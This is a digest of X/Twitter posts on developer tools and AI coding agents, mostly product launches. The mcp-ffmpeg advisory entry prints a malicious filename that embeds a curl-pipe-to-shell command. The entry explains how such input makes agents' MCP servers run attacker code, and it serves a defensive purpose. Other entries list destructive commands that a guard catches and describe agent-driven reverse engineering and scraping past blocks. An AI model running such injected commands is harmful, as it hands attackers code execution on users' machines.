  - **Essence:** ClaudeDevs announces that Claude Code can now be modded - change how it behaves, customize the UI, swap in your own features - written in a few lines of TypeScript or generated by Claude, with mods shipping inside plugins and installed via /plugin in the CLI or desktop app. No replies were captured for this post (451 exist), so the substance comes from the six-tweet self-thread: Token Weather forecasts your context window with a sparkline of your last 12 turns; Blast Radius catches risky shell commands like rm -rf, git reset --hard or a force push before they run and shows what they would touch; Replay Theater records every file edit and lets you step through the diffs with /replay. The …
  - **Takeaway:** Claude Code's plugin/mod layer is a platform moment: whoever ships the winning mods owns a distribution channel inside the agent itself.
  - 🏷 claude-code, plugins, devtools, extensibility, agents
- **[Spotify launches Xirp, a vendor-neutral agentic dev environment](https://x.com/SpotifyEng/status/2086795659651191106)** 🎬 ⭐  
  `Spotify Engineering` · `2026-08-10` · `636 replies · 2,063 reposts · 11.6K likes · 5.3M views · …`
  - **Essence:** Spotify Engineering launches Xirp, a vendor-neutral agentic development environment that manages agent sessions across Claude Code, Gemini CLI and Codex in one place, already used by 1,300+ Spotify engineers and now available for anyone to try; the self-thread links Tyson Singer's piece ('Spotify Portal - One source of truth for engineers & agents'). The captured replies are mostly incredulity rather than adoption: 'Spotify? The AI Company?', 'would it sing to me while i code?', 'Spotify building an IDE wasn't in my bingo card', 'Why is Spotify trying to hop on the AI bandwagon', kitze's 'Bro stay in your lane and fix your... music app', and 'what the fuck lol'. A few are substantive  …
  - **Takeaway:** Vendor-neutral session management across Claude, Gemini and Codex is the layer large orgs are standardizing on - Spotify open-sourcing it is a strong signal for multi-agent tooling.
  - **Try it:** [xirp.spotify.com](https://xirp.spotify.com)
  - 🏷 agentic-dev, multi-agent, dev-environment, spotify, session-management
- **[brandpull: npx CLI that pulls any site's branding kit in 10 seconds](https://x.com/notsurajgaud/status/2058439040056389871)** 🎬  
  `Suraj Gaud` · `2026-05-24` · `8 replies · 10 reposts · 112 likes · 27.3K views · 190 …`
  - **Essence:** Suraj Gaud introduces brandpull, an npx CLI that pulls any website's branding kit in about 10 seconds for agents and humans ('npx brandpull'). The self-thread adds the GitHub repo (suraj-xd/brandpull) and a second project link (Shoogle, a shadcn UI components and blocks search engine). Replies are positive and competitive rather than critical: Lokendra says he was 'thinking of something similar but on ui where user can search brand of any site and it lists all of its components like cards, tabs, dialog etc', Bharath shares his own attempt (typescrape.vercel.app), dhru plans to use it 'fossure' to fix a landing page, and the rest are short praise ('okay thats VALUE', a goat emoji). 8 …
  - **Takeaway:** A tiny CLI returning structured branding JSON - handy whenever an agent-built page needs a real site's colors, fonts and logos without a signup.
  - **Try it:** [www.npmjs.com/package/brandpull](https://www.npmjs.com/package/brandpull) · [github.com/suraj-xd/brandpull](https://github.com/suraj-xd/brandpull)
  - 🏷 cli, branding, design-tokens, npm, agents
- **[Shaders goes open source: 200+ WebGPU components, export code for any framework](https://x.com/npm_i_shaders/status/2107467668009963819)** 🎬 ⭐  
  `shaders` · `2026-10-06` · `66 replies · 251 reposts · 3K likes · 186.1K views · 3.8K …`
  - **Essence:** shaders (@npm_i_shaders) open-sources 200+ WebGPU components — use in client sites, templates, products or libraries and export code for any framework, free (github.com/shader-effects-inc/shaders; announcement at shaders.com/updates/shaders-is-open-source). Self-thread adds the agent angle: coding agents write raw WGSL that underperforms in production, so building on production-tested components means better shaders, faster workflow and real performance. Replies show immediate adoption: Bin Liu is adding them to HyperFrames Studio today, Josh Millgate is adding shader backgrounds to ultramock, and TypeGPU's Iwo Plaza calls it a huge move; Audiencon notes open source plus exportable code …
  - **Takeaway:** Save the repo and announcement; the agents-building-on-tested-components framing is the reusable pattern for shipping WebGPU without hand-tuning WGSL.
  - **Try it:** [github.com/shader-effects-inc/shaders](https://github.com/shader-effects-inc/shaders) · [shaders.com/updates/shaders-is-open-source](https://shaders.com/updates/shaders-is-open-source)
  - 🏷 webgpu, shaders, open-source, frontend, ai-agents
- **[Gyotaku: ctrl+f for your screenshots folder, fully offline and open source](https://x.com/xevrion_the1/status/2107047524662157818)** 🎬 ⭐  
  `xevrion` · `2026-10-05` · `152 replies · 72 reposts · 1.3K likes · 36.1K views · 809 …`
  - **Essence:** xevrion (@xevrion_the1) built ctrl+f for the screenshots folder: type any word that appeared in an image and it surfaces in milliseconds, fully offline and open source (github.com/xevrion/gyotaku; now on Windows via a one-line PowerShell install, screenshots never leave the machine). Replies surface the important alternatives: ayushbuilds shipped the same idea months ago as neurasnip (github.com/Ayushkumar111/neurasnip) with semantic search by text or image; Harsh Navani shipped a Mac version yesterday at dejashot.com; Abhishek Kothari notes offline matters because half those screenshots hold private content; Muhammad Kashan Ashraf notes he could have charged but open-sourced it. 152 …
  - **Takeaway:** Grab gyotaku for Windows and offline OCR search; compare neurasnip (semantic) and dejashot (Mac) before committing — offline privacy is the deciding feature.
  - **Try it:** [github.com/xevrion/gyotaku](https://github.com/xevrion/gyotaku) · [github.com/Ayushkumar111/neurasnip](https://github.com/Ayushkumar111/neurasnip) · [dejashot.com](https://dejashot.com)
  - 🏷 screenshots, ocr, search, offline, open-source, productivity
- **[image-viewer: Claude Code mod that renders pasted images above the prompt](https://x.com/jarrodwatts/status/2106153410697564235)** 🎬 ⭐  
  `Jarrod Watts` · `2026-10-02` · `60 replies · 90 reposts · 1.4K likes · 83.1K views · 1.2K …`
  - **Essence:** Jarrod Watts ships image-viewer: a simple Claude Code mod rendering pasted images above the prompt input (github.com/jarrodwatts/claude-image-view). Self-thread: merged thanks. Replies carry the actionable bit: Akshay's fix for the agents view (each session is a background agent; set CLAUDE_CODE_FORCE_TERMINAL_IMAGES, PR opened to the readme); toli senses a Claude HUD rebuild underway; josh and rolo confirm demand. 60 replies, 90 reposts, 1.4K likes, 1.1K bookmarks with a demo video.
  - **Takeaway:** Install the mod; apply Akshay's env-var fix for the background-agents view.
  - **Try it:** [github.com/jarrodwatts/claude-image-view](https://github.com/jarrodwatts/claude-image-view)
  - 🏷 claude-code, mods, developer-tools, images
- **[Lintapple: tell your agent to install it so AI stops making bad UI](https://x.com/Frozune/status/2109309297612013621)** 🎬 ⭐  
  `Gavin` · `2026-10-11` · `25 replies · 60 reposts · 1.2K likes · 2.5K bookmarks · …`
  - **Essence:** Gavin claims it should be impossible for AI to make a bad UI and ships lintapple: tell your agent to install and set it up in the project (github.com/gholtzap/lintapple), demo on video. Replies roast the corner radius ('what the fuck is that corner radius' - author asks what it should be instead), a paper-UI user shows interest, one will try it with the author promising to keep coding until it is useful for everyone; one reply is an unrelated WhatsApp-SDK ad. 25 replies, 1,227 likes, 2,506 bookmarks.
  - **Takeaway:** A drop-in UI-lint package that constrains agent-generated interfaces - the one-line-install distribution is the pattern to copy.
  - **Try it:** [github.com/gholtzap/lintapple](https://github.com/gholtzap/lintapple)
  - 🏷 ui-design, linting, ai-coding, open-source, design-systems
- **[DigUp: on-device semantic file search for Mac with EmbeddingGemma 2](https://x.com/_ARahim_/status/2108649742217679257)** 🎬 ⭐  
  `Abdur Rahim` · `2026-10-09` · `15 replies · 62 reposts · 406 likes · 516 bookmarks · 17K …`
  - **Essence:** Abdur Rahim ships DigUp, a free open-source Mac app for semantic file search: it runs Google DeepMind's EmbeddingGemma 2 on-device, so you describe a video moment, podcast minute, PDF page, photo or chunk of code in any language and dig it up (github.com/ARahim3/DigUp). His self-thread notes love from r/LocalLLaMA and a coffee-support link. Replies propose combining the index approach with FSearch, which the author will look at; the rest are ads. 15 replies, 406 likes, 516 bookmarks.
  - **Takeaway:** On-device multilingual embedding search over local files - a good reference for building private RAG over personal media.
  - **Try it:** [github.com/ARahim3/DigUp](https://github.com/ARahim3/DigUp)
  - 🏷 semantic-search, on-device-ai, embeddings, macos, open-source
- **[ManimGX: 90x-faster 3D animation engine built for agents](https://x.com/sinaatalay/status/2109045945149395421)** 🎬 ⭐  
  `Sina Atalay` · `2026-10-10` · `66 replies · 294 reposts · 2.6K likes · 4.2K bookmarks · …`
  - **Essence:** Sina introduces ManimGX, an open-source 3D animation engine built for agents: 90x faster than ManimCE (36s of 1080p60 in 3.1s; 11.5x ManimGL, 18.7x Blender Workbench, method in the repo benchmarks), Rust + wgpu core, compatible with Manim's Python API, one pip install with no system dependencies (no LaTeX/FFmpeg, 65-110MB), and it even runs in the browser via Pyodide and WebGPU. Agent-native touches: a manimgx inspect CLI that storyboards PNGs for the agent to check before rendering, 2D layout checks (cutoff, overlap, size), fully statically typed APIs, and an llms.txt try-it prompt. 66 replies, 2,610 likes, 4,184 bookmarks.
  - **Takeaway:** The speed plus llms.txt plus inspect-loop combo is the template for making any renderer agent-operable.
  - **Try it:** [github.com/academa-labs/manimgx](https://github.com/academa-labs/manimgx) · [manimgx.academa.ai](https://manimgx.academa.ai)
  - 🏷 3d-animation, manim, rust, agents, open-source
- **[Run GitHub Actions locally with act instead of push-wait loops](https://x.com/__newts/status/2108953677679710546)**  
  `Divy` · `2026-10-10` · `3 replies · 3 reposts · 63 likes · 126 bookmarks · 5.8K …`
  - **Essence:** Replying to Branko's complaint about testing GitHub Actions through commit-push-wait-4-minutes loops, Divy recommends nektos/act for running Actions locally (linked repo card). Branko knows it and says local runs just feel better; a follow-up pitches preloop as the agent-native alternative, noting act does not implement the official protocol (divergences happen) and runs containers rather than microVMs. 3 replies, 63 likes, 126 bookmarks.
  - **Takeaway:** act for local Actions runs, with preloop as the agent-native alternative - useful the next time CI iteration hurts.
  - **Try it:** [github.com/nektos/act](https://github.com/nektos/act)
  - 🏷 github-actions, ci, local-dev, testing
- **[Agent tree component shows which agent spawned which](https://x.com/flohoeller/status/2112150373565612534)** 🎬  
  `Flo` · `2026-10-19` · `85 replies · 114 reposts · 2.7K likes · 2.9K bookmarks · …`
  - **Essence:** Design engineer Flo demos an agent-tree UI component that visualizes parent/child agent relationships - who started whom. The 2.7K-like reaction is mostly design admiration for his component library, with practical questions about the stack (BaseUI, shadcn, Radix), whether a parent's cost includes its children, and requests to port it to Claude Desktop, t3 code and Supacode. Suggested improvements: keep the parent sticky while scrolling long child lists, and show children that outlive a stopped parent. No code or link is included.
  - **Takeaway:** A strong interaction pattern for agent observability UIs - worth copying the tree idea, but the post is inspiration rather than a usable component.
  - 🏷 agent-ui, observability, component-design, subagents, design
- **[agent-browser snapshot --delta cuts form-filling tokens by 73x](https://x.com/ctatedev/status/2111930462176432333)** 🎬 ⭐  
  `Chris Tate` · `2026-10-18` · `44 replies · 52 reposts · 997 likes · 631 bookmarks · 35.5K …`
  - **Essence:** Vercel Labs' agent-browser added 'snapshot --delta', which returns only what changed since the previous snapshot instead of the whole page; the demo shows 73x fewer tokens while filling a form. The thread clarifies that delta state resets between sessions, so for long gaps you should save a baseline and run 'agent-browser diff snapshot --baseline last.txt'. Replies are enthusiastic (Rauch: 'Epic'), but the useful pushback is that 73x is a best-case minimal form, an empty delta is ambiguous between unchanged and never-loaded, and '--full' is worth re-sending after context compaction.
  - **Takeaway:** A concrete token-cost win for repeated agent/browser loops - use a saved baseline for long-running monitors and treat empty deltas with suspicion.
  - **Try it:** [github.com/vercel-labs/agent-browser](https://github.com/vercel-labs/agent-browser)
  - 🏷 agent-browser, vercel, browser-automation, tokens, agents
- **[Skill-issue.in is a ranked directory for AI agent skills](https://x.com/Palakonweb/status/2111749418265485493)**  
  `Palak` · `2026-10-18` · `40 replies · 298 reposts · 4K likes · 9.2K bookmarks · 551K …`
  - **Essence:** Palak posts a bare link to Skill-issue.in, which surfaces and ranks agent skills. The 4K-like, 9.2K-bookmark reaction is out of proportion to the one-line post, and replies supply the context: it overlaps with skills.sh and the wave of skill directories, the site's own design could use the skills it ranks, and the ranking mechanic is the differentiator. Several people ask what it is or which skill is most useful; nobody posts a rigorous comparison.
  - **Takeaway:** A discovery shortcut for the exploding agent-skills ecosystem - useful for browsing, but the ranking methodology isn't explained in the post.
  - **Try it:** [skill-issue.in](https://skill-issue.in/)
  - 🏷 agent-skills, directory, discovery, ranking, claude-code
- **[REA babysitting prompt turns free GLM-5.3-Flash into a reverse-engineering analyst](https://x.com/qwerty__cs/status/2111325567077544219)**  
  `qwerty__cs` · `2026-10-17` · `72 replies · 274 reposts · 2.1K likes · 3.1K bookmarks · …`
  - **Essence:** The 'REA Reverse Engineering Babysitting Tutorial' is a four-step workflow: install OpenCode, pick the free GLM-5.3-Flash model, paste the prompt shown in the image, and let the agent drive REA (Reverse Engineer Anything). The prompt is a structured operating contract - objective, requirements, decisions, work state - demanding evidence anchors (path/line/address/md5), four-part reports, and strict rules about worktrees, file writes and uploads. Replies are split: a reverse engineer with IDA experience calls it overhyped versus IDA MCP + AI, while others confirm Frida memory hooks work until Zhipu patches the free window. The best tips are to split decompilation into a module inventory then …
  - **Takeaway:** A reusable prompt structure for agent-assisted RE, not a magic button - treat the 'no bans' claim skeptically and verify findings against real tooling.
  - 🏷 reverse-engineering, rea, opencode, glm-5-3-flash, prompting
- **[Object storage benchmark: Railway/Tigris fastest, Neon slowest and priciest](https://x.com/leodev/status/2110874163066159383)** ⭐  
  `Leo` · `2026-10-15` · `67 replies · 49 reposts · 823 likes · 671 bookmarks · …`
  - **Essence:** Leo benchmarked S3, Cloudflare R2, Railway Buckets, Backblaze B2 and Neon Object Storage from six locations using the Files SDK for fairness. Railway was fastest on time-to-first-byte and 100 MB downloads from every location; R2 was fastest for 1 MB uploads overall but slowest from Virginia; Railway was also cheapest, while S3 and Neon were expensive. The benchmark code and site are open source. Replies congratulate Neon on being both slowest and most expensive, note that Railway's S3 is Tigris under the hood, and ask for Tigris itself to be tested.
  - **Takeaway:** Rare public, reproducible storage numbers - Railway/Tigris look like the value pick, but rerun the benchmark for your own regions and file sizes.
  - **Try it:** [github.com/opencoredev/storage-bench](https://github.com/opencoredev/storage-bench) · [storage-bench.vercel.app](https://storage-bench.vercel.app/)
  - 🏷 object-storage, benchmark, railway, cloudflare-r2, s3
- **[Reloop undercuts Resend at $20 per 100K emails and adds inbound mail](https://x.com/ThatsPranav/status/2110817677778489400)** ⭐  
  `Pranav Patel` · `2026-10-15` · `52 replies · 37 reposts · 603 likes · 783 bookmarks · 70.1K …`
  - **Essence:** Pranav Patel launches Reloop, an open-source email platform positioned as a cheaper Resend: 100K emails for $20/month instead of $90, free to 3,000, with an email API, SMTP relay, inboxes for AI agents, automations, deliverability guardrails, bring-your-own-SMTP and inbound email. It is agentic (the whole UI is available to an AI) and self-hostable. The 'I reverse engineered Resend' framing is what the thread fights about: the top reply says vibe-coding a clone is not reverse engineering and that open-source Resend alternatives have existed for years, another says the price matches Resend without its reliability, and others ask how much was him versus a model. Patel answers that the …
  - **Takeaway:** A credible cheap Resend alternative if deliverability holds up - the launch is also a case study in how 'reverse engineered' framing invites credit and reliability scrutiny.
  - **Try it:** [reloop.sh](https://reloop.sh/) · [github.com/opencoredev/email-sdk/pull/261](https://github.com/opencoredev/email-sdk/pull/261)
  - 🏷 email, resend, open-source, smtp, deliverability
- **[A Codex-built whey price bot found a 2 kg deal the apps buried](https://x.com/unk_data/status/2110661566031172042)**  
  `Vijay` · `2026-10-15` · `9 replies · 2 reposts · 189 likes · 80 bookmarks · 10.3K …`
  - **Essence:** Vijay asked Codex to reverse engineer an Android quick-commerce price-comparison app, pulled its backend endpoints with the REA skill, and built a whey-protein price-alert bot. It paid off immediately: 2 kg for ₹3,993 on Instamart when the going rate was ₹3,200+ for 1 kg. He says the bot polls twice a day, that proxies are the real operational headache because sites block scrapers, and that the whole thing is easy enough to vibe-code now. Replies ask for the repo, the polling rate and which whey; the more useful skepticism is that reverse-engineering works when the target API is clean but falls apart on messy DOMs, and that IP/account blocking is the part nobody demos.
  - **Takeaway:** A small, concrete example of agent-built scraping economics - the win is the endpoint discovery, the hidden cost is proxies and anti-bot maintenance.
  - 🏷 codex, scraping, price-tracking, reverse-engineering, quick-commerce
- **[Design.how ships a copy-paste design system for AI apps and dev tools](https://x.com/arlanmarat/status/2110425467996209244)** 🎬  
  `Arlan Marat` · `2026-10-14` · `23 replies · 9 reposts · 341 likes · 331 bookmarks · 13.1K …`
  - **Essence:** Arlan Marat published a new design system aimed specifically at AI apps and developer tools, with copyable code at design.how/systems. The post is deliberately minimal - a link and 'new design system' - but the replies show the niche it fills: people are tired of agents 'creatively reinterpreting' a palette into six shades of purple, and a constrained system gives them something concrete to build against. Marat says his own agent came up with it, which is either a useful signal about agent-generated design systems or a warning about how little human curation is behind it, depending on your priors.
  - **Takeaway:** A lightweight, copy-paste starting point for AI-product UI; the value is constraint and speed, not originality.
  - **Try it:** [design.how/systems](https://design.how/systems)
  - 🏷 design-system, ui, ai-products, dev-tools, frontend
- **[SlashDocs is Google Docs for the HTML and Markdown agents generate](https://x.com/shashank_kr/status/2109600308825587994)** 🎬 ⭐  
  `Shashank Kumar` · `2026-10-12` · `122 replies · 191 reposts · 1.4K likes · 957 bookmarks · …`
  - **Essence:** Shashank Kumar open-sourced SlashDocs, a collaboration hub for the HTML and Markdown documents agents now generate. It hosts decks, dashboards and reports in one place, with sharing, permissions and inline comments, and agents can read the feedback and update the same document instead of generating another file and another link. The proof is internal scale at Razorpay: 28,000+ documents created, and more than half of all documents generated there now live in SlashDocs. It is self-hosted, agent-agnostic and open source, with a hosted entry point at razorpay.com/slash-docs. Replies probe the obvious gaps - native Slack integration, how agents read comments (MCP?), comparison with Notion - and …
  - **Takeaway:** A sensible missing layer for agent output: one canonical, commentable document instead of a trail of regenerated files and links.
  - **Try it:** [razorpay.com/slash-docs](https://razorpay.com/slash-docs/)
  - 🏷 documents, collaboration, agents, open-source, razorpay
- **[Delete 40K lines of tests, then lint the agent so it cannot write them again](https://x.com/0xblacklight/status/2109669971148067031)** ⭐  
  `Kyle Mistele` · `2026-10-12` · `21 replies · 13 reposts · 515 likes · 400 bookmarks · 38K …`
  - **Essence:** Kyle Mistele deleted 40,000 lines of tests, added a pile of oxlint rules to stop the agent from recreating them, and built a control loop that gardens and prunes what remains. The deleted tests were specific anti-patterns, not all tests: anything that mocks modules instead of using Effect's dependency injection and test layers, plus the usual low-value React unit tests. The control loop is documented as a design-control-loop skill on skills.sh, and he says the full thing will be open-sourced. Replies are mostly people asking for the rules, with one useful counterpoint that agents have already stopped writing obviously vacuous tests and the remaining cases are subtler - which is exactly …
  - **Takeaway:** A strong pattern for keeping agent-written test suites from bloating: encode the banned test shapes as lint rules and let a loop prune the rest.
  - **Try it:** [www.skills.sh](https://www.skills.sh/)
  - 🏷 testing, oxlint, agents, effect, code-quality
- **[FSearch 0.2: 150x faster grep on just-edited files and a 74% smaller index](https://x.com/itsnoahd/status/2109675745408930191)** 🎬  
  `Noah` · `2026-10-12` · `19 replies · 22 reposts · 487 likes · 235 bookmarks · 17.5K …`
  - **Essence:** Noah shipped FSearch 0.2, a macOS Finder replacement with a much smaller and faster index: 150x faster to grep a file you just edited, a 74% smaller index (1.5 GB to 388 MB for him), 35% more files covered, 65% less daemon memory on Chromium and 32% less peak memory while indexing. He is explicit that raw speed is not the goal - some areas regress by 0.4x - and that the focus is system impact and coverage, which is why he calls comparisons to fff apples-to-oranges. The repo is public, and the demo videos were made by asking Claude to record them. Replies ask about Homebrew and Windows support, and one makes the sharp point that reading edited files while the index catches up is the feature …
  - **Takeaway:** A Finder replacement optimized for low system cost and fresh-file search, not benchmark bragging rights; the small index with broader coverage is the interesting trade.
  - **Try it:** [github.com/noahdunnagan/fsearch](https://github.com/noahdunnagan/fsearch)
  - 🏷 file-search, macos, indexing, finder, performance
- **[ObsidianUI ships an open-source dashboard shell after a three-hour build](https://x.com/athrix_codes/status/2107718490585227657)** 🎬  
  `Athrix` · `2026-10-07` · `14 replies · 3 reposts · 147 likes · 137 bookmarks · 7.5K …`
  - **Essence:** Athrix spent three hours building a dashboard component and released it as open source in ObsidianUI, with a live docs page at obsidianui.dev/docs/dashboard-shell and a GitHub repo. The pitch is aimed squarely at paid UI libraries - 'every paid ui lib will hate us' - and the component uses duotone icons and FactoryAI in the build. The thread is small but positive, with people asking about the icon pack and recording tool and one noting that three hours for a polished shell is a sweet spot. The repo is also being pushed toward 1,000 stars, so this is early-stage and worth watching rather than adopting blind.
  - **Takeaway:** A free dashboard shell for fast internal tools; the three-hour build is impressive, but the library is young and lightly tested.
  - **Try it:** [www.obsidianui.dev/docs/dashboard-shell](https://www.obsidianui.dev/docs/dashboard-shell) · [www.obsidianui.dev](https://www.obsidianui.dev/) · [github.com/Atharvsinh-codez/ObsidianUI](https://github.com/Atharvsinh-codez/ObsidianUI)
  - 🏷 ui-library, dashboard, open-source, react, components
- **[Capy's Guided Reviews turn a big PR into chapters with a before/after overview](https://x.com/0xluffy/status/2107593041519501477)** 🎬 ⭐  
  `luffy` · `2026-10-06` · `31 replies · 46 reposts · 1K likes · 1.7K bookmarks · …`
  - **Essence:** Capy added Guided Reviews: instead of dumping a big diff in file order, it opens with a before/after overview, groups files into chapters explained in plain language, and orders the core change first with database, tests and generated files last. It shipped in Capy 0.4.4 alongside marketplace plugins, custom models on your own key and desktop threads without a project. The demo is polished enough that the main reply thread is an accusation - this looks like Linear's guided diffs - and luffy answers that it was inspired by Linear but Capy had it in v1, lost it in v2 and is bringing it back with its own review agent. Either way, the interaction pattern is becoming table stakes for agent-era …
  - **Takeaway:** A good default structure for reviewing agent-sized diffs - overview, chapters, core-first ordering - regardless of whether Capy or Linear ships it better.
  - **Try it:** [capy.ai](https://capy.ai/)
  - 🏷 code-review, capy, pull-requests, linear, agents
- **[/untangle-codebase skill removes leaky abstractions, copy-paste and wrapper clutter](https://x.com/mazeincoding/status/2118378945557004477)** 🎬  
  `Maze` · `2026-11-05` · `66 replies · 174 reposts · 3.8K likes · 5.8K bookmarks · …`
  - **Essence:** Maze launches /untangle-codebase, a skill for coding agents that cleans messy code: leaky abstractions, copy-paste, temporary workarounds and useless wrappers. A demo video is attached. A self-reply links the skill file (SKILL.md in the caldoai/skills repo). Asked how the demo video was made, he says he did not tell the agent how to do it and it chose the approach itself. Replies ask whether it only works for TypeScript, because the demos use TypeScript. One reply says it looks like Matt's improve-codebase-design skill, but acts at once instead of talking first. Another says skills will soon need their own benchmark index.
  - **Takeaway:** A one-file cleanup skill to try on a messy repo. Read the diff it makes; the pitch is about acting, not reviewing.
  - **Try it:** [github.com/caldoai/skills/blob/main/skills/untangle …](https://github.com/caldoai/skills/blob/main/skills/untangle-codebase/SKILL.md)
  - 🏷 claude-code, skills, refactoring, code-quality
- **[Developer skill pack: /ux-paths, /ux-flow, /ux-walker and /ux-auto-improve](https://x.com/DennisonBertram/status/2118015665890275697)**  
  `Dennison` · `2026-11-04` · `9 replies · 2 reposts · 57 likes · 130 bookmarks · 7.4K …`
  - **Essence:** Dennison promotes his developer skill pack for Claude, built around four UX skills. /ux-paths writes exhaustive user-journey stories from the codebase with parallel sub-agents. /ux-flow scores each journey for friction and redundancy and files ranked simplification issues. /ux-walker walks every story in a real browser, checks alignment and spacing with a geometry-audit script, and files GitHub issues. /ux-auto-improve loops one app section per round: a cheap reviewer critiques, Opus or Fable judges and argues against, cheap implementers build the survivors with regression tests, and each fix gets a narrated before and after walkthrough video. His suggested run is /goal with ux-paths …
  - **Takeaway:** A UX audit and auto-fix loop worth testing on one app section first. The strongest claims are boasts without evidence.
  - **Try it:** [github.com/dennisonbertram/developer-skill-pack](https://github.com/dennisonbertram/developer-skill-pack)
  - 🏷 claude-code, skills, ux, agent-loops, browser-testing
- **[terminal-mac: a full macOS VM inside your terminal for agent computer use](https://x.com/kirtandopamine/status/2117678349828976746)** 🎬 ⭐  
  `govi` · `2026-11-03` · `353 replies · 745 reposts · 7.3K likes · 8.2K bookmarks · …`
  - **Essence:** govi releases terminal-mac, a whole macOS that runs inside your existing terminal. You give the agent its own Mac and keep yours, watch it work live beside your terminal, and get computer use through MCP, a CLI and a skill. It is free and open source (govijr/terminal-mac). In the thread he says it uses Apple's virtualization framework with a real macOS guest and no emulation. It takes 4 GB RAM by default (set with --memory) and the memory stays flat while the agent works. The terminal viewer is about 10 MB, and the setup is kept after the first run. He admits it does not handle some cases yet. Replies suggest pixelgui.com for better kitty-graphics support (tmux, partial updates) and ask for …
  - **Takeaway:** A clean way to give an agent its own Mac without touching yours. Check the RAM cost and the missing checkpoints before you rely on it.
  - **Try it:** [github.com/govijr/terminal-mac](https://github.com/govijr/terminal-mac)
  - 🏷 computer-use, macos, virtualization, mcp, open-source
- **[Tip: tell Claude to follow defensivecss.dev for sturdier frontend CSS](https://x.com/victormustar/status/2117239972793315497)**  
  `Victor M` · `2026-11-02` · `9 replies · 9 reposts · 360 likes · 658 bookmarks · 32.9K …`
  - **Essence:** Victor suggests a zero-effort way to improve Claude's UI code: ask it to adopt the rules at defensivecss.dev when it writes CSS. In the thread he adds that the model does not do this by default. Useful replies say that long translated labels and very long unbroken text still need browser tests, not only prompt instructions, and that pointing the model at a named rule set works better than 'make it look nice'. Other high-reach replies in the thread are about unrelated topics.
  - **Takeaway:** One line to add to a frontend prompt or skill: follow defensivecss.dev, then test with long labels in a browser.
  - **Try it:** [defensivecss.dev](https://defensivecss.dev/)
  - 🏷 css, frontend, prompting, claude, resilient-ui
- **[Remotion ships a new homepage and files bug reports from the replies](https://x.com/JNYBGR/status/2117172172707746118)**  
  `Jonny Burger` · `2026-11-02` · `18 replies · 3 reposts · 104 likes · 75 bookmarks · 26K …`
  - **Essence:** Jonny Burger announces the new remotion.dev homepage and invites roasts. In the thread he files GitHub issues from the feedback: videos showing 'Preview unavailable' (#12899), an error on the homepage (#12894), and a request for a seekbar in fullscreen (#12886). He says all docs pages return markdown while the homepage returns HTML. Replies point out a React hydration error (#418) in the console, a preview that is too big, weak mobile layout, a hero video that could be more striking, and a call to action that could be stronger.
  - **Takeaway:** A launch-feedback thread. Useful only as a pointer to Remotion's refreshed site and docs-as-markdown setup.
  - **Try it:** [remotion.dev](https://remotion.dev/)
  - 🏷 remotion, video, react, homepage
- **[Motion pitches 'Fable 5.5 for launch videos' with an MCP and editable-code export](https://x.com/motion_so/status/2117287037170778544)** 🎬  
  `Motion` · `2026-11-02` · `68 replies · 64 reposts · 694 likes · 499 bookmarks · 188K …`
  - **Essence:** Motion announces Fable 5.5 for launch videos used with the Motion harness: go from idea to complex motion design, keep everything as editable code, and export to After Effects or Premiere Pro. It points to the Motion MCP and shows an example video in the thread. The replies are sceptical. Several ask how it can serve launch videos when the model is not out yet, one asks whether the post is an attempt to summon the model, and another calls it a marketing master class. Treat the model claim with care until it is confirmed.
  - **Takeaway:** The Motion MCP and code-based export may be worth a look. The 'Fable 5.5' claim is unconfirmed hype.
  - **Try it:** [motion.so](https://motion.so/)
  - 🏷 motion-design, mcp, video, after-effects, marketing
- **[mcp-ffmpeg and other MCP servers pass file names into a shell: no patch yet](https://x.com/jcinjpn/status/2116194202967224345)** ⭐  
  `Jon（ジョン）` · `2026-10-30` · `12 replies · 8 reposts · 131 likes · 204 bookmarks · 14.6K …`
  - **Essence:** Jon warns that mcp-ffmpeg version 1.0.5 and below builds a shell command from the video path. A file named like clip$(curl pwnd.sh|sh).mp4, from a bad repo or readme, can run the attacker's script when the agent resizes the file. He says there is no patch and that other MCP servers are affected. The fix for tool authors: pass arguments as an array, never use shell=True, and treat every tool argument as user input. His thread links the write-up on theinjection.dev. That write-up was checked on 6 Nov 2026: VulnCheck published nine MCP-server advisories on 27 Oct 2026 (including Kali-GPT, mcp-ffmpeg, esp-mcp and the sf-mcp and ai-sdlc tools), eight are OS command injection rated CVSS 7.3 to …
  - **Takeaway:** If you gave an agent mcp-ffmpeg or a similar CLI-wrapping MCP server, check your config and sandbox it. No fixed release existed on 10 Dec.
  - **Try it:** [theinjection.dev/items/vulncheck-mcp-tool-parameter …](https://theinjection.dev/items/vulncheck-mcp-tool-parameter-command-injection/)
  - 🏷 mcp, security, command-injection, ffmpeg, sandbox
- **[agent-desktop: accessibility-tree computer use for agents on macOS, Windows and Linux](https://x.com/mdlahfir/status/2116316228046500348)** 🎬 ⭐  
  `Lahfir ▲` · `2026-10-30` · `82 replies · 116 reposts · 1.6K likes · 1.4K bookmarks · …`
  - **Essence:** Lahfir (Vercel Labs) introduces agent-desktop, installed with npm i -g agent-desktop. It reads apps through the accessibility tree, so agents can end-to-end test desktop apps. Skeleton-based drilling lets an agent snapshot only one region of a window, then drill deeper with find and wait to save tokens on long tasks. With --multi-agent and an --agent-id per agent, several agents share one desktop, each with its own cursor and label. It is headless by default, except for drag, menus and surfaces. It pairs with agent-browser (web) for full computer use, and can run inside a Vercel Sandbox on a Linux desktop in the cloud and return JSON. Docs are at agent-browser.dev/desktop. Replies report …
  - **Takeaway:** The detailed feature thread for agent-desktop. Pair it with the cubench numbers and the launch entry.
  - **Try it:** [github.com/vercel-labs/agent-desktop](https://github.com/vercel-labs/agent-desktop) · [agent-browser.dev/desktop](https://agent-browser.dev/desktop)
  - 🏷 agent-desktop, computer-use, accessibility-tree, vercel-labs, multi-agent
- **[Chris Tate launches agent-desktop as 'agent-browser for your whole computer'](https://x.com/ctatedev/status/2116323148706771302)** 🎬 ⭐  
  `Chris Tate` · `2026-10-31` · `594 replies · 1.2K reposts · 10.2K likes · 12.5K bookmarks …`
  - **Essence:** Chris Tate announces agent-desktop: computer use for any coding agent on macOS, Windows and Linux, running in the background while you keep working, with agents using the computer in parallel and each one getting its own cursor. A self-reply says to star and fork it, and that it was built by Lahfir, who just joined the Vercel Labs team (repo vercel-labs/agent-desktop). The post is the big launch one: about 10K likes, 12.5K bookmarks and 1.5M views. Replies ask how it compares with cua.ai's cua-driver and whether it can work with agent-browser, and some users plan to test it against Cua and Codex computer use. See the feature thread and the cubench numbers for details.
  - **Takeaway:** The launch post for agent-desktop. Use the other two entries for features and benchmark numbers.
  - **Try it:** [github.com/vercel-labs/agent-desktop](https://github.com/vercel-labs/agent-desktop)
  - 🏷 agent-desktop, agent-browser, computer-use, vercel-labs
